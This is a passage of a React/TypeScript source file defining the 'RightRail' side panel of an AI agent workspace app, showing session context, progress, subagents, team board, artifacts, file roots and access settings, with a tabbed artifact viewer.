import { useEffect, useRef, useState, type ReactNode } from "react";
import type { SessionSandbox } from "./SandboxChip";
import { useTranslation } from "react-i18next";
import {
  getAgentTasks,
  getArtifacts,
  getJournalCases,
  getRoots,
  readArtifact,
  revealArtifact,
  type AgentTaskInfo,
  type ArtifactContent,
  type ArtifactInfo,
  type Board,
  type JournalCase,
  type RootInfo,
} from "../api";
import { relativeTime } from "./ConnectorMessageCard";
import { AgentGlyph } from "./AgentGlyph";
import type { ContextInfo, SessionInfo, TodoItem } from "../types";
import { AccessSection } from "./AccessSection";
import { ContextPanel, ContextSummary } from "./RailContext";
import { BoardSection } from "./BoardPanel";
import { TeamRail } from "./TeamRail";
import type { TeamSummary } from "../teamView";
import type { TraceRow } from "../obs3";
import { TraceIndex } from "./TraceIndex";
import { RailStretchContext, StretchButton, useRailStretchState } from "../railStretch";
import type { WorkerFilter } from "../teamRoster";

import { Icon } from "./Icon";
import type { SessionUsage } from "../types";
import { Markdown, OPEN_ARTIFACT_EVENT } from "./Markdown";
import { ImageCanvasPreview } from "./ImageCanvasPreview";
import { localizeServerNotice } from "../localizeServerNotice";
import { isTauri, saveFileAs } from "../tauri";
import { PaneResizeHandle } from "./PaneResizeHandle";
// (ContextInfo/SessionUsage power the Context section; see RailContext.tsx.)

const MAX_ARTIFACT_TABS = 8;
/** Tab opened via "+" — home: quick actions + artifacts list (not the session rail). */
const RAIL_PANEL_TAB = "__rail_panel__";

type Panel = "context" | "progress" | "trace" | "agents" | "artifacts" | "finals" | "board" | "journal" | "team" | "files";

// Quiet file-type icons for the artifact list (the colored kind pills read as noisy).
function kindIcon(kind: string): "file" | "fileCode" | "image" | "table" | "folder" {
  if (kind === "folder") return "folder";
  if (kind === "image") return "image";
  if (kind === "html" || kind === "code") return "fileCode";
  if (kind === "csv" || kind === "sheet") return "table";
  return "file"; // markdown, text, pdf, everything else
}

// Fallback kind for an artifact: link whose path isn't in the list (yet) — mirrors the
// server's extension mapping closely enough for the viewer to pick a renderer.
function kindFromPath(path: string): string {
  const ext = (path.split(".").pop() || "").toLowerCase();
  if (["png", "jpg", "jpeg", "gif", "svg", "webp"].includes(ext)) return "image";
  if (["html", "htm"].includes(ext)) return "html";
  if (ext === "md") return "markdown";
  if (["csv", "tsv"].includes(ext)) return "csv";
  if (ext === "pdf") return "pdf";
  if (["docx", "docm"].includes(ext)) return "docx";
  if (["xlsx", "xls", "xlsm", "ods"].includes(ext)) return "sheet";
  if (["pptx", "pptm"].includes(ext)) return "pptx";
  if (["ppt", "doc"].includes(ext)) return "office";
  if (["py", "js", "ts", "tsx", "jsx", "json", "sh", "css"].includes(ext)) return "code";
  return "text";
}

function joinArtifactPath(base: string, name: string): string {
  const trimmed = base.replace(/[/\\]+$/, "");
  const sep = trimmed.includes("\\") && !trimmed.includes("/") ? "\\" : "/";
  return `${trimmed}${sep}${name}`;
}

function parentArtifactPath(path: string): string | null {
  const trimmed = path.replace(/[/\\]+$/, "");
  const uni = trimmed.replace(/\\/g, "/");
  if (!uni || uni === "/") return null;
  // Windows drive root: C: or C:/
  if (/^[A-Za-z]:\/?$/.test(uni)) return null;
  const idx = uni.lastIndexOf("/");
  if (idx < 0) return null;
  if (idx === 0) return "/";
  const parent = uni.slice(0, idx);
  // Keep original backslash style when the path was Windows-like.
  if (trimmed.includes("\\") && !trimmed.includes("/")) return parent.replace(/\//g, "\\");
  return parent;
}

function sameArtifactPath(a: string, b: string): boolean {
  const norm = (p: string) => p.replace(/\\/g, "/").replace(/\/+$/, "").toLowerCase();
  return norm(a) === norm(b);
}

interface Props {
  active: boolean;
  teamView?: ReactNode;
  sessionId: string;
  refreshKey: number;
  toolNames: string[];
  todo: TodoItem[];
  running: boolean;
  // Fires when a full artifact preview opens/closes, so the app can auto-collapse the left nav
  // to give the preview (PDF/webpage/sheet) more room (#3).
  onPreviewChange?: (open: boolean) => void;
  // §32: the rail is the ONE session panel for every persona. Artifacts (scratch-side
  // deliverables), Files (all roots), and Access all render for every session (UX-036/037).
  showArtifacts?: boolean;
  personaId?: string;
  projectScoped?: boolean;
  workspace?: string;
  branch?: string | null;
  scratchPrimary?: boolean;
  openAccessKey?: number;
  onOpenIntegrations?: () => void;
  // FB-015: window occupancy for the Context section (from `ready`/assistant_message).
  context?: ContextInfo | null;
  // Per-model token totals for the Context section's model rows.
  sessionUsage?: SessionUsage;
  // Bumped by agent_task events; the Subagents section refetches its registry.
  agentTaskKey?: number;
  // Environment block: where this session runs. Absent machineName = this machine.
  machineName?: string;
  machineOffline?: boolean;
  // OPE-219: the session's sandbox, for the Access section's Sites group.
  sandbox?: SessionSandbox | null;
  onSandbox?: (next: SessionSandbox) => void;
  onOpenSandboxSettings?: () => void;
  // Agent teams (OPE-96): App owns board data (the plan gate needs it too);
  // the rail renders the summary section and the expand affordance.
  board?: Board | null;
  onExpandBoard?: () => void;
  onOpenBoardItem?: (id: number) => void;
  // Drawer restructure (seventeenth pass): the team lives HERE, not in the sidebar —
  // member rows + the # team chat row. `isLead` also suppresses Progress (the board
  // is the lead's progress surface).
  isLead?: boolean;
  teamMembers?: SessionInfo[];
  teamChatEnabled?: boolean;
  teamChatUnread?: number;
  // Tokens by model for the lead plus its workers (spec §5) — shown under the members.
  teamUsage?: SessionUsage;
  onOpenTeamChat?: () => void;
  onOpenWorker?: (s: SessionInfo) => void;
  onOpenTeamView?: () => void;
  onOpenWorkers?: (filter: WorkerFilter) => void;
  teamSummary?: TeamSummary | null;
  teamMachine?: string;
  // Bumped when a [.](board:) chip in the transcript is clicked — expands the Board section.
  openBoardKey?: number;
  // UX-060: the trace index — one row per message of yours; a row goes to the message and
  // opens its turn's trace. The section is the one way into the trace from the rail.
  traceRows?: TraceRow[];
  onOpenTrace?: (row: TraceRow) => void;
}

export function RightRail({
  active,
  teamView,
  sessionId,
  refreshKey,
  toolNames,
  todo,
  running,
  onPreviewChange,
  showArtifacts = true,
  personaId,
  projectScoped,
  workspace,
  branch,
  scratchPrimary,
  openAccessKey = 0,
  onOpenIntegrations,
  context = null,
  sessionUsage,
  agentTaskKey = 0,
  machineName,
  machineOffline = false,
  sandbox = null,
  onSandbox,
  onOpenSandboxSettings,
  board,
  onExpandBoard,
  onOpenBoardItem,
  isLead = false,
  teamMembers = [],
  teamChatEnabled = false,
  teamChatUnread = 0,
  teamUsage,
  onOpenTeamChat,
  onOpenWorker,
  onOpenTeamView,
  onOpenWorkers,
  teamSummary,
  teamMachine,
  openBoardKey = 0,
  traceRows = [],
  onOpenTrace,
}: Props) {
  const { t } = useTranslation();
  // UX-060: full width for the rail's wide form (trace, artifact), remembered per device.
  const stretch = useRailStretchState();
  // Seventeenth pass: every panel starts collapsed and nothing auto-expands — a count
  // chip is the maximum signal. One exception survives (solo sessions only): Progress
  // still auto-opens the first time a live turn has todos.
  const [open, setOpen] = useState<Record<Panel, boolean>>({
    context: false,
    progress: false,
    trace: false,
    agents: false,
    artifacts: false,
    finals: false,
    board: false,
    journal: false,
    team: false,
    files: false,
  });
  const autoOpenedProgress = useRef(false);
  useEffect(() => {
    if (!isLead && running && todo.length > 0 && !autoOpenedProgress.current) {
      autoOpenedProgress.current = true;
      setOpen((prev) => ({ ...prev, progress: true }));
    }
  }, [running, todo.length, isLead]);
  // A board chip in the transcript deep-links here: expand the Board section.
  const seenBoardKey = useRef(openBoardKey);
  useEffect(() => {
    if (openBoardKey === seenBoardKey.current) return;
    seenBoardKey.current = openBoardKey;
    setOpen((prev) => ({ ...prev, board: true }));
  }, [openBoardKey]);
  const [artifacts, setArtifacts] = useState<ArtifactInfo[]>([]);
  const finalArtifacts = artifacts.filter((a) => a.final);
  // UX-037 Files: the session's roots (workspace/scratch/grants) — the entry points of
  // the file explorer.
  const [rootDirs, setRootDirs] = useState<RootInfo[]>([]);
  const [journal, setJournal] = useState<JournalCase[]>([]);
  // Multi-tab artifact viewer (open several files side-by-side in the rail).
  const [tabs, setTabs] = useState<ArtifactInfo[]>([]);
  const [activePath, setActivePath] = useState<string | null>(null);
  const [panelTabOpen, setPanelTabOpen] = useState(false);
  const selected = tabs.find((t) => t.path === activePath) ?? null;
  const panelActive = panelTabOpen && activePath === RAIL_PANEL_TAB;
  const [content, setContent] = useState<ArtifactContent | null>(null);
  const artifactListRequest = useRef(0);
  const artifactContentRequest = useRef(0);
  const sessionRef = useRef(sessionId);
  sessionRef.current = sessionId;
  // Tracks wide preview/panel/team open for edge-triggered onPreviewChange.
  const prevPreviewOpen = useRef(false);

  const openArtifactTab = (artifact: ArtifactInfo) => {
    setTabs((prev) => {
      if (prev.some((t) => t.path === artifact.path)) return prev;
      const next = [...prev, artifact];
      return next.length > MAX_ARTIFACT_TABS ? next.slice(next.length - MAX_ARTIFACT_TABS) : next;
    });
    setActivePath(artifact.path);
  };

  /** Folder browser: change path inside the active tab instead of stacking tabs. */
  const navigateFolderTab = (fromPath: string, next: ArtifactInfo) => {
    setTabs((prev) =>
      prev.map((t) =>
        t.path === fromPath
          ? {
              ...t,
              path: next.path,
              abs_path: next.abs_path ?? next.path,
              name: next.name,
              kind: next.kind || "folder",
              browseRoot: next.browseRoot ?? t.browseRoot,
              origin: next.origin ?? t.origin,
            }
          : t,
      ),
    );
    setActivePath(next.path);
  };

  const closeArtifactTab = (path: string) => {
    const idx = tabs.findIndex((t) => t.path === path);
    if (idx < 0) return;
    const next = tabs.filter((t) => t.path !== path);
    setTabs(next);
    if (next.length === 0) {
      // Last file tab closed → dismiss wide chrome and collapse the right rail
      // (do not fall back to the narrow session inspector).
      setPanelTabOpen(false);
      setActivePath(null);
      prevPreviewOpen.current = false;
      onPreviewChange?.(false);
      return;
    }
    setActivePath((cur) => {
      if (cur !== path) return cur;
      return next[Math.min(idx, next.length - 1)].path;
    });
  };

  const clearArtifactTabs = () => {
    setTabs([]);
    setActivePath(null);
    setPanelTabOpen(false);
  };

  const [accessBoostKey] = useState(0);
  const openRailPanelTab = () => {
    setPanelTabOpen(true);
    setActivePath(RAIL_PANEL_TAB);
  };

  const closeRailPanelTab = () => {
    setPanelTabOpen(false);
    setActivePath((cur) => {
      if (cur !== RAIL_PANEL_TAB) return cur;
      return tabs.length ? tabs[tabs.length - 1].path : null;
    });
  };

  // Every refresh owns a monotonically increasing request id. Session switches, live refreshes,
  // and manual refreshes can overlap; only the newest response may update this rail.
  const refreshArtifacts = (
    onLoaded?: (list: ArtifactInfo[]) => void,
    onError?: () => void,
  ) => {
    const request = ++artifactListRequest.current;
    return getArtifacts(sessionId)
      .then((list) => {
        if (request !== artifactListRequest.current) return;
        setArtifacts(list);
        onLoaded?.(list);
      })
      .catch(() => {
        if (request !== artifactListRequest.current) return;
        setArtifacts([]);
        onError?.();
      });
  };

  const loadArtifactContent = (artifact: ArtifactInfo) => {
    const request = ++artifactContentRequest.current;
    setContent(null);
    return readArtifact(sessionId, artifact.path)
      .then((next) => {
        if (request === artifactContentRequest.current) setContent(next);
      })
      .catch(() => {
        if (request === artifactContentRequest.current) setContent(null);
      });
  };

  // Artifacts are session-owned. Drop the previous session's visible state before starting
  // this session's fetch so filenames never linger while the replacement request is pending.
  useEffect(() => {
    artifactListRequest.current += 1;
    artifactContentRequest.current += 1;
    setArtifacts([]);
    clearArtifactTabs();
    setContent(null);
  }, [sessionId]);

  useEffect(() => {
    if (!active || !showArtifacts) {
      artifactListRequest.current += 1;
      return;
    }
    refreshArtifacts();
    return () => {
      artifactListRequest.current += 1;
    };
  }, [active, sessionId, refreshKey, showArtifacts]);

  useEffect(() => {
    if (!active) return;
    getRoots(sessionId).then(setRootDirs).catch(() => setRootDirs([]));
  }, [active, sessionId, refreshKey]);
  // Access / AddFolderForm mutations broadcast this; keep the Files section in sync.
  useEffect(() => {
    const onChanged = (e: Event) => {
      if ((e as CustomEvent).detail !== sessionId) return;
      getRoots(sessionId).then(setRootDirs).catch(() => setRootDirs([]));
    };
    window.addEventListener("coworker:roots-changed", onChanged);
    return () => window.removeEventListener("coworker:roots-changed", onChanged);
  }, [sessionId]);

  // Async subagents (OPE-257): the registry view, refetched on every agent_task event.
  const [agentTasks, setAgentTasks] = useState<AgentTaskInfo[]>([]);
  useEffect(() => setAgentTasks([]), [sessionId]);
  useEffect(() => {
    if (!active) return;
    getAgentTasks(sessionId).then(setAgentTasks).catch(() => setAgentTasks([]));
  }, [active, sessionId, refreshKey, agentTaskKey]);

  // Journal cases surface only when a board exists — same visibility rule as the
  // Board section, so plain sessions carry zero team chrome.
  useEffect(() => {
    if (!active || !board?.space) {
      setJournal([]);
      return;
    }
    getJournalCases(sessionId).then(setJournal).catch(() => setJournal([]));
  }, [active, sessionId, refreshKey, board?.space]);

  useEffect(() => {
    if (selected) loadArtifactContent(selected);
    else {
      artifactContentRequest.current += 1;
      setContent(null);
    }
    return () => {
      artifactContentRequest.current += 1;
    };
  }, [selected?.path, sessionId]);

  // Notify the app when a preview opens/closes (drives nav collapse + rail hide).
  // Edge-triggered on the ACTUAL transition — a callback-identity change must never
  // replay "open" while the viewer sits open (that re-collapsed a nav the user had
  // just expanded; owner-hit 2026-08-21). Last-file close also calls this sync in
  // closeArtifactTab so the session inspector never flashes before hide.
  useEffect(() => {
    const open = !!selected || panelActive || !!teamView;
    if (open !== prevPreviewOpen.current) {
      prevPreviewOpen.current = open;
      onPreviewChange?.(open);
    }
  }, [!!selected, panelActive, !!teamView, onPreviewChange]);
  useEffect(() => {
    if (teamView) {
      clearArtifactTabs();
      setContent(null);
    }
  }, [!!teamView]);

  const reloadSelected = () => {
    if (!selected) return Promise.resolve();
    return loadArtifactContent(selected);
  };

  // §34 (UX-016): [Title](artifact:path) chips in the transcript open the viewer directly.
  // Resolve against the loaded list first; on a miss, refresh once (the file may be
  // seconds old), then fall back to a minimal record — readArtifact validates the path.
  // Registered even while the rail is HIDDEN (owner-hit 2026-08-15): the chip fires ONE
  // event, and App's unhide listener and this one race it — gating this on `active`
  // dropped the selection, so the first click only opened an empty rail.
  useEffect(() => {
    if (!sessionId) return;
    const minimal = (path: string): ArtifactInfo => ({
      path,
      name: path.split("/").pop() || path,
      kind: kindFromPath(path),
      size: 0,
      modified_at: 0,
    });
    const match = (list: ArtifactInfo[], path: string) =>
      list.find(
        (a) =>
          a.path === path ||
          a.abs_path === path ||
          a.path.endsWith("/" + path) ||
          (a.abs_path != null && (a.abs_path.endsWith("/" + path) || a.abs_path.endsWith("\\" + path))) ||
          a.name === path,
      );
    const onOpen = (e: Event) => {
      const path = String((e as CustomEvent).detail?.path || "");
      if (!path) return;
      const found = match(artifacts, path);
      if (found) {
        openArtifactTab(found);
        return;
      }
      // Not routed through the list request id: App unhides the rail on this same
      // event, and that refresh would supersede this one and drop the selection
      // (owner-hit 2026-10-25). Only a session switch mid-flight discards the answer.
      const owner = sessionId;
      getArtifacts(owner)
        .then((list) => {
          if (owner !== sessionRef.current) return;
          setArtifacts(list);
          openArtifactTab(match(list, path) ?? minimal(path));
        })
        .catch(() => {
          if (owner === sessionRef.current) openArtifactTab(minimal(path));
        });
    };
    window.addEventListener(OPEN_ARTIFACT_EVENT, onOpen);
    return () => window.removeEventListener(OPEN_ARTIFACT_EVENT, onOpen);
  }, [sessionId, artifacts]);

  // Glance rows only when they carry signal — default "本机" / "临时文件夹" omit.
  const showEnvMachine = Boolean(machineName) || machineOffline;
  const showEnvFolder = Boolean(workspace) && !scratchPrimary;
  const showEnvSandbox = Boolean(sandbox && sandbox.state !== "off");
  const showEnv = showEnvMachine || showEnvFolder || showEnvSandbox;

  const railSections = (
        <div className="rail-shell" data-testid="rail-shell">
          {showEnv && (
          <header className="rail-zone rail-zone-env">
            <div className="rail-env" data-testid="rail-env">
              {showEnvMachine && (
              <div className="rail-env-row">
                <Icon name="monitor" size={15} />
                <span className="rail-env-main">{machineName || t("rail.env_this_machine")}</span>
                {machineOffline && <span className="rail-env-tag">{t("rail.env_offline")}</span>}
              </div>
              )}
              {showEnvFolder && (
              <div className="rail-env-row" title={workspace}>
                <Icon name="folder" size={15} />
                <span className="rail-env-main">
                  {workspace.split("/").pop() || workspace}
                </span>
                {branch && (
                  <span className="rail-env-sub">
                    <Icon name="branch" size={12} /> {branch}
                  </span>
                )}
              </div>
              )}
              {showEnvSandbox && sandbox && (
                <button
                  className="rail-env-row rail-env-btn"
                  data-testid="rail-env-sandbox"
                  onClick={onOpenSandboxSettings}
                  title={t("rail.env_sandbox_open")}
                >
                  <Icon name="shield" size={15} />
                  <span className="rail-env-main">
                    {sandbox.state !== "sandboxed"
                      ? t("rail.env_not_sandboxed")
                      : sandbox.provider
                        ? t("rail.env_sandboxed", { provider: sandbox.provider })
                        : t("rail.env_sandboxed_plain")}
                  </span>
                  <span className={"rail-env-dot " + (sandbox.state === "sandboxed" ? "ok" : "warn")} />
                </button>
              )}
            </div>
          </header>
          )}

          {/* Zone: session status (context / progress / trace / agents / board / team). */}
          <div className="rail-zone rail-zone-status">
            {context && (
              <RailSection
                title={t("rail.context_title")}
                summary={<ContextSummary info={context} />}
                open={open.context}
                onToggle={() => setOpen({ ...open, context: !open.context })}
              >
                <ContextPanel info={context} usage={sessionUsage} />
              </RailSection>
            )}

            {!isLead && (
              <RailSection
                title={t("rail.progress_title")}
                summary={
                  running
                    ? t("rail.sum_working")
                    : todo.length
                      ? t("rail.sum_done_of", { done: todo.filter((i) => i.status === "done").length, total: todo.length })
                      : undefined
                }
                open={open.progress}
                onToggle={() => setOpen({ ...open, progress: !open.progress })}
              >
                <ProgressSummary running={running} toolNames={toolNames} todo={todo} />
              </RailSection>
            )}

            {traceRows.length > 0 && onOpenTrace && (() => {
              const issues = traceRows.reduce((n, r) => n + r.issues, 0);
              return (
                <RailSection
                  title={t("rail.trace_title")}
                  summary={
                    t("rail.trace_turns", { count: traceRows.length }) +
                    (issues ? " · " + t("rail.trace_issues", { count: issues }) : "")
                  }
                  summaryAttention={issues > 0}
                  open={open.trace}
                  onToggle={() => setOpen({ ...open, trace: !open.trace })}
                >
                  <TraceIndex rows={traceRows} onPick={onOpenTrace} testId="rail-trace" />
                </RailSection>
              );
            })()}

            {agentTasks.length > 0 && (() => {
              const act = agentTasks.filter((a) => a.status === "running").length;
              const waiting = agentTasks.filter((a) => a.status === "waiting").length;
              const rest = agentTasks.length - act - waiting;
              const parts = [
                waiting ? t("rail.agents_waiting", { count: waiting }) : "",
                act ? t("rail.agents_running", { count: act }) : "",
                rest ? t("rail.agents_done", { count: rest }) : "",
              ].filter(Boolean);
              const live = agentTasks.filter((a) => a.status === "running" || a.status === "waiting");
              const compress = agentTasks.length > 10;
              const rows = compress ? live : agentTasks;
              const grid = compress ? agentTasks.filter((a) => !live.includes(a)) : [];
              const statusLine = (a: AgentTaskInfo) =>
                a.status === "waiting"
                  ? t("rail.agent_waiting")
                  : a.status === "running"
                    ? t("rail.agent_running")
                    : a.status === "error"
                      ? t("rail.agent_error")
                      : a.status === "canceled"
                        ? t("rail.agent_canceled")
                        : relativeTime(a.finished || a.created, t);
              return (
                <RailSection
                  title={t("rail.agents_title")}
                  summary={
                    <>
                      <span className="agent-chips" data-testid="agent-chips">
                        {agentTasks.slice(0, 5).map((a) => (
                          <AgentGlyph key={a.id} seed={a.icon_seed ?? 0} size={14} />
                        ))}
                      </span>
                      {parts.join(" · ")}
                    </>
                  }
                  summaryAttention={waiting > 0}
                  open={open.agents}
                  onToggle={() => setOpen({ ...open, agents: !open.agents })}
                >
                  <div className="agent-list" data-testid="agent-tasks">
                    {rows.map((a) => (
                      <div className="agent-row" key={a.id} title={a.task}>
                        <AgentGlyph seed={a.icon_seed ?? 0} size={18} />
                        <span className="agent-label">
                          <span className="agent-name">{a.label}</span>
                          <span className={"agent-sub" + (a.status === "waiting" ? " attention" : "")}>
                            {statusLine(a)}
                          </span>
                        </span>
                        <span className={"agent-dot " + a.status} />
                      </div>
                    ))}
                    {grid.length > 0 && (
                      <div className="agent-grid" data-testid="agent-grid">
                        {grid.map((a) => (
                          <span key={a.id} className="agent-grid-item" title={`${a.label} · ${statusLine(a)}`}>
                            <AgentGlyph seed={a.icon_seed ?? 0} size={17} />
                          </span>
                        ))}
                      </div>
                    )}
                  </div>
                </RailSection>
              );
            })()}

            {!isLead && board?.space && (() => {
              const attention = board.items.filter((i) => i.state === "blocked" || i.state === "review").length;
              const active = board.items.filter((i) => i.state === "open" || i.state === "in_progress").length;
              return <RailSection title={t("rail.board_title")} open={open.board}
                summary={attention ? t("rail.sum_board_attention", { count: attention }) : active ? t("rail.sum_board_open", { count: active }) : undefined}
                summaryAttention={attention > 0}
                onToggle={() => setOpen({ ...open, board: !open.board })}
                action={<button className="rail-mini-btn" data-testid="board-expand" onClick={onExpandBoard} title={t("rail.board_expand")}><Icon name="panelOpen" size={13} /></button>}>
                <BoardSection board={board} onExpand={() => onExpandBoard?.()} onOpenItem={onOpenBoardItem} />
              </RailSection>;
            })()}

            {teamMembers.length > 0 && <TeamRail key={sessionId} leadSessionId={sessionId} members={teamMembers} summary={teamSummary}
              open={open.team} onToggle={() => setOpen({ ...open, team: !open.team })}
              usage={teamUsage} machine={teamMachine} chatEnabled={teamChatEnabled} unread={teamChatUnread}
              onChat={onOpenTeamChat} onWorker={onOpenWorker} onTeam={onOpenTeamView} onWorkers={onOpenWorkers} />}

            {board?.space && journal.length > 0 && (
              <RailSection
                title={t("rail.journal_title")}
                summary={String(journal.length)}
                open={open.journal}
                onToggle={() => setOpen({ ...open, journal: !open.journal })}
              >
                <div className="journal-list" data-testid="journal-list">
                  {journal.map((c) => (
                    <div className="journal-row" key={c.case}>
                      <Icon name="file" size={13} />
                      <span className="journal-case">{c.case}</span>
                      <span className="journal-count">{t("rail.journal_entries", { count: c.entries })}</span>
                    </div>
                  ))}
                </div>
              </RailSection>
            )}
          </div>

          {/* Zone: work results (artifacts + files) — left column in the wide panel. */}
          <div className="rail-zone rail-zone-work">
            <div className="rail-zone-label">{t("rail.zone_work")}</div>
            {showArtifacts && (
            <>
            <RailSection
              title={t("rail.finals_title")}
              summary={finalArtifacts.length ? String(finalArtifacts.length) : undefined}
              open={open.finals}
              onToggle={() => setOpen({ ...open, finals: !open.finals })}
              action={
                <>
                  {finalArtifacts.length > 0 && (
                    <button
                      className="rail-mini-btn"
                      onClick={(e) => { e.stopPropagation(); revealArtifact(sessionId, finalArtifacts[0].path, "reveal"); }}
                      title={t("rail.show_folder")}
                    >
                      <Icon name="folder" size={13} />
                    </button>
                  )}
                  <button className="rail-mini-btn" onClick={(e) => { e.stopPropagation(); refreshArtifacts(); }} title={t("rail.refresh")}><Icon name="refresh" size={13} /></button>
                </>
              }
            >
              {finalArtifacts.length === 0 ? (
                <div className="rail-muted">{t("rail.finals_empty")}</div>
              ) : (
                <div className="artifact-list" data-testid="final-artifact-list">
                  {finalArtifacts.slice(0, 16).map((a) => (
                    <button className="artifact-row" key={`final-${a.path}`} onClick={() => openArtifactTab(a)}>
                      <span className="artifact-ico" title={a.kind}>
                        <Icon name={kindIcon(a.kind)} size={17} />
                      </span>
                      <span className="artifact-name">
                        {a.name}
                        <span className="artifact-row-meta">{formatBytes(a.size)} · {formatTime(a.modified_at)}</span>
                      </span>
                      <span className="artifact-open">{t("rail.open")}</span>
                    </button>
                  ))}
                </div>
              )}
            </RailSection>
            <RailSection
              title={t("rail.artifacts_title")}
              summary={artifacts.length ? String(artifacts.length) : undefined}
              open={open.artifacts}
              onToggle={() => setOpen({ ...open, artifacts: !open.artifacts })}
              action={
                <>
                  {artifacts.length > 0 && (
                    <button
                      className="rail-mini-btn"
                      onClick={(e) => { e.stopPropagation(); revealArtifact(sessionId, artifacts[0].path, "reveal"); }}
                      title={t("rail.show_folder")}
                    >
                      <Icon name="folder" size={13} />
                    </button>
                  )}
                  <button className="rail-mini-btn" onClick={(e) => { e.stopPropagation(); refreshArtifacts(); }} title={t("rail.refresh")}><Icon name="refresh" size={13} /></button>
                </>
              }
            >
              {artifacts.length === 0 ? (
                <div className="rail-muted">{t("rail.artifacts_empty")}</div>
              ) : (
                <div className="artifact-list" data-testid="artifact-list">
                  {artifacts.slice(0, 16).map((a) => (
                    <button className="artifact-row" key={a.path} onClick={() => openArtifactTab(a)}>
                      <span className="artifact-ico" title={a.kind}>
                        <Icon name={kindIcon(a.kind)} size={17} />
                      </span>
                      <span className="artifact-name">
                        {a.name}
                        <span className="artifact-row-meta">{formatBytes(a.size)} · {formatTime(a.modified_at)}</span>
                      </span>
                      <span className="artifact-open">{t("rail.open")}</span>
                    </button>
                  ))}
                </div>
              )}
            </RailSection>
            </>
            )}

            {rootDirs.length > 0 && (
              <RailSection
                title={t("rail.crumb_files")}
                summary={String(rootDirs.length)}
                open={open.files}
                onToggle={() => setOpen({ ...open, files: !open.files })}
              >
                <div className="artifact-list" data-testid="files-roots">
                  {rootDirs.map((r) => (
                    <button
                      className="artifact-row"
                      key={r.path}
                      data-testid="files-root-row"
                      onClick={() =>
                        openArtifactTab({
                          path: r.path,
                          abs_path: r.path,
                          name: r.label || r.path.split("/").pop() || r.path,
                          kind: "folder",
                          size: 0,
                          modified_at: 0,
                          origin: "files",
                          browseRoot: r.path,
                        })
                      }
                      title={r.path}
                    >
                      <span className="artifact-ico">
                        <Icon name="folder" size={17} />
                      </span>
                      <span className="artifact-name">
                        {r.label || r.path.split("/").pop() || r.path}
                        <span className="artifact-row-meta">
                          {r.writable ? t("rail.root_read_write") : t("rail.root_read_only")}
                          {!r.exists ? ` · ${t("root.missing")}` : ""}
                        </span>
                      </span>
                      <span className="artifact-open">{t("rail.browse")}</span>
                    </button>
                  ))}
                </div>
              </RailSection>
            )}
          </div>

          {/* Zone: permissions / access — right column in the wide panel. */}
          <div className="rail-zone rail-zone-access">
            <div className="rail-zone-label">{t("rail.zone_access")}</div>
            <AccessSection
              key={sessionId}
              sessionId={sessionId}
              personaId={personaId}
              projectScoped={projectScoped}
              workspace={workspace}
              branch={branch}
              scratchPrimary={scratchPrimary}
              openKey={openAccessKey + accessBoostKey}
              onOpenIntegrations={onOpenIntegrations}
              sandbox={sandbox}
              onSandbox={onSandbox}
              onOpenSandboxSettings={onOpenSandboxSettings}
            />
          </div>
        </div>
  );

  if (!active) return null;

  return (
    <RailStretchContext.Provider value={stretch}>
    <aside className={"right-rail" + (selected || panelActive || teamView ? " artifact-mode" : "") + ((selected || panelActive || teamView) && stretch.stretched ? " stretched" : "")}>
      {teamView && !stretch.stretched && <div className="team-resize-handle" role="separator" aria-label={t("teamview.resize")} aria-orientation="vertical" tabIndex={0}
        onKeyDown={e => { if (e.key !== "ArrowLeft" && e.key !== "ArrowRight") return; e.preventDefault(); const width = e.currentTarget.parentElement!.getBoundingClientRect().width + (e.key === "ArrowLeft" ? 32 : -32); document.documentElement.style.setProperty("--team-rail-w", Math.min(window.innerWidth * .75, Math.max(320, width)) + "px"); }}
        onPointerDown={e => { e.preventDefault(); e.currentTarget.setPointerCapture(e.pointerId); }}
        onPointerMove={e => { if (e.currentTarget.hasPointerCapture(e.pointerId)) document.documentElement.style.setProperty("--team-rail-w", Math.min(window.innerWidth * .75, Math.max(320, window.innerWidth - e.clientX)) + "px"); }}
        onPointerUp={e => e.currentTarget.releasePointerCapture(e.pointerId)} />}
      {!teamView && !stretch.stretched && (
        <PaneResizeHandle
          edge={selected || panelActive ? "artifact-rail" : "rail"}
          label={selected || panelActive ? t("topbar.resize_artifact_panel") : t("topbar.resize_side_panel")}
        />
      )}
      {teamView ? teamView :
      selected || panelActive ? (
        <ArtifactViewer
          sessionId={sessionId}
          tabs={tabs}
          panelActive={panelActive}
          panelOpen={panelTabOpen}
          panelLabel={t("rail.new_tab")}
          panel={
            <ArtifactHomePanel
              sessionId={sessionId}
              artifacts={artifacts}
              onOpenArtifact={openArtifactTab}
            />
          }
          artifact={selected}
          content={content}
          onReload={reloadSelected}
          onSelectTab={setActivePath}
          onOpenPanel={openRailPanelTab}
          onClosePanel={closeRailPanelTab}
          onCloseTab={closeArtifactTab}
          onOpenEntry={(path, opts) => {
            const name = path.split(/[/\\]/).pop() || path;
            if (opts?.dir && selected) {
              navigateFolderTab(selected.path, {
                path,
                abs_path: path,
                name,
                kind: "folder",
                size: 0,
                modified_at: 0,
                origin: selected.origin,
                browseRoot: selected.browseRoot,
              });
              return;
            }
            openArtifactTab({
              path,
              name,
              kind: kindFromPath(path),
              size: 0,
              modified_at: 0,
              origin: selected?.origin,
            });
          }}
          onNavigateFolder={(path) => {
            if (!selected) return;
            const name = path.split(/[/\\]/).pop() || path;
            navigateFolderTab(selected.path, {
              path,
              abs_path: path,
              name,
              kind: "folder",
              size: 0,
              modified_at: 0,
              origin: selected.origin,
              browseRoot: selected.browseRoot,
            });
          }}
        />
      ) : (
        railSections
      )}
    </aside>
    </RailStretchContext.Provider>
  );
}

// The Board section's header chip: the attention states (blocked/review) when present,
// otherwise a quiet active count. Full per-state summary stays on the topbar button.
function ProgressSummary({ running, toolNames, todo }: { running: boolean; toolNames: string[]; todo: TodoItem[] }) {
  const { t } = useTranslation();
  if (todo.length) {
    return (
      <div className="rail-todo-list">
        {todo.map((item, index) => (
          <div className={"rail-todo " + item.status} key={index}>
            <span className="rail-todo-mark" />
            <span>{item.content}</span>
          </div>
        ))}
        {running && (
          <div className="rail-muted">
            {toolNames.length ? t("rail.tool_calls", { count: toolNames.length }) : t("rail.working")}
          </div>
        )}
      </div>
    );
  }
  if (running) {
    return (
      <div className="rail-muted">
        {toolNames.length ? t("rail.working_task_with_tools", { count: toolNames.length }) : t("rail.working_task")}
      </div>
    );
  }
  return (
    <div className="rail-muted">
      {t("rail.empty_state")}
    </div>
  );
}

function RailSection({
  title,
  open,
  onToggle,
  children,
  action,
  summary,
  summaryAttention,
}: {
  title: string;
  open: boolean;
  onToggle: () => void;
  children: ReactNode;
  action?: ReactNode;
